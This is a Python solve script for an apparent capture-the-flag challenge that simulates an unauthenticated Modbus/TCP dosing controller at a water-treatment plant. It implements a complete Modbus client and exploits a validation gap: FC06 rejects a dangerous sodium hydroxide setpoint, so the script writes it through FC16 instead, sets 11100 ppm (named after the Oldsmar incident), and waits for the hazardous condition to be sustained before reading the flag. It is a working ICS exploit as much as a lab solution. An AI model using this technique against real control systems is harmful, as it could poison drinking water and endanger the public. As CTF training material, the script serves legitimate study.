#!/usr/bin/env python3
"""
OT#001 - WTP-1 Dosing Station  (BUG|PWN CTF - OT Briefings)
Water-Treatment-Modbus

Vulnerability
-------------
The dosing PLC exposes Modbus/TCP on port 6000 with no authentication.

Holding registers (FC03/FC06/FC16):
    0 : NaOH setpoint  [ppm]   engineering range 0..200 (validated on FC06)
    1 : measured NaOH  [ppm]   ramps toward the setpoint
    2 : pump running
    3 : controller mode
  100+: status block; the flag is stored here as inert data and only becomes
        readable after the loop has actually reached a hazardous concentration.

FC06 (Write Single Register) enforces the 0..200 ppm range on register 0:
writing 500 or 11100 returns exception 03 (ILLEGAL DATA VALUE).

FC16 (Write Multiple Registers) does NOT enforce that range. Writing a two
register block that starts at register 0 slips the value past the check.

Once the measured concentration has ramped to the dangerous setpoint and held
there ("sustained, dangerous dosing condition"), registers 100..118 contain the
flag as big-endian ASCII pairs terminated by a NUL word.

Usage:
    python3 solve.py [host] [port]
"""
import socket
import struct
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else "169.58.126.107"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 6000

DANGEROUS_SETPOINT = 11100  # ppm (the Oldsmar value)
FLAG_BASE = 100            # first register of the status/flag block
FLAG_WORDS = 32


class ModbusTCP:
    def __init__(self, host, port, timeout=6.0):
        self.sock = socket.create_connection((host, port), timeout=timeout)
        self.sock.settimeout(timeout)
        self.tid = 1

    def _recvn(self, n):
        buf = b""
        while len(buf) < n:
            chunk = self.sock.recv(n - len(buf))
            if not chunk:
                raise EOFError("connection closed by peer")
            buf += chunk
        return buf

    def request(self, pdu, unit=1):
        tid = self.tid
        self.tid = (self.tid + 1) & 0xFFFF
        frame = struct.pack(">HHHB", tid, 0, len(pdu) + 1, unit) + pdu
        self.sock.sendall(frame)
        hdr = self._recvn(6)
        length = struct.unpack(">H", hdr[4:6])[0]
        return hdr, self._recvn(length)

    def read_holding(self, start, count, unit=1):
        _, body = self.request(bytes([3]) + struct.pack(">HH", start, count), unit)
        fc = body[1]
        if fc & 0x80:
            raise RuntimeError("Modbus exception %d" % body[2])
        n = body[2] // 2
        return list(struct.unpack(">" + "H" * n, body[3:3 + 2 * n]))

    def write_single(self, reg, value, unit=1):
        _, body = self.request(bytes([6]) + struct.pack(">HH", reg, value), unit)
        if body[1] & 0x80:
            raise RuntimeError("FC06 rejected: exception %d" % body[2])
        return True

    def write_multiple(self, start, values, unit=1):
        pdu = (bytes([16]) + struct.pack(">HHB", start, len(values), 2 * len(values))
               + b"".join(struct.pack(">H", v) for v in values))
        _, body = self.request(pdu, unit)
        if body[1] & 0x80:
            raise RuntimeError("FC16 rejected: exception %d" % body[2])
        return True

    def close(self):
        self.sock.close()


def main():
    plc = ModbusTCP(HOST, PORT)
    try:
        print("[*] connected to %s:%d" % (HOST, PORT))
        print("[*] registers 0..5 at connect: %s" % plc.read_holding(0, 6))

        # FC06 is range-checked and will refuse this value.
        try:
            plc.write_single(0, DANGEROUS_SETPOINT)
            print("[!] FC06 unexpectedly accepted the setpoint")
        except RuntimeError as exc:
            print("[*] FC06 range check blocked the setpoint (%s) -- as expected" % exc)

        # FC16 does not range-check register 0, so a 2-register block slips through.
        plc.write_multiple(0, [DANGEROUS_SETPOINT, 0])
        print("[+] FC16 wrote setpoint=%d ppm to register 0 (range check bypassed)"
              % DANGEROUS_SETPOINT)

        deadline = time.time() + 90
        flag = None
        while time.time() < deadline:
            head = plc.read_holding(0, 4)
            block = plc.read_holding(FLAG_BASE, FLAG_WORDS)
            if any(block):
                raw = b"".join(v.to_bytes(2, "big") for v in block)
                text = raw.split(b"\x00", 1)[0]
                if b"CTF{" in text:
                    flag = text.decode("utf-8", "replace")
                    print("[+] hazard sustained: setpoint=%d measured=%d ppm"
                          % (head[0], head[1]))
                    break
            time.sleep(0.5)
        else:
            print("[-] flag block never populated within timeout")
            return 1

        print("[+] FLAG: %s" % flag)
        return 0
    finally:
        plc.close()


if __name__ == "__main__":
    sys.exit(main())
